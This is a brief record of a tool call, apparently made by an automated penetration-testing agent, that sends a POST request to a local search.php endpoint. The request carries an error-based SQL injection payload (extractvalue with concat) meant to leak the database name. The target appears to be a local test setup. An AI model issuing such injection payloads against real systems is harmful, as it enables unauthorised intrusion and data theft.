# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect XPATH syntax error or ~database~ in response","directly_call_identifier":"sqli_error_extractvalue_search","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))-- ","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"}}
```

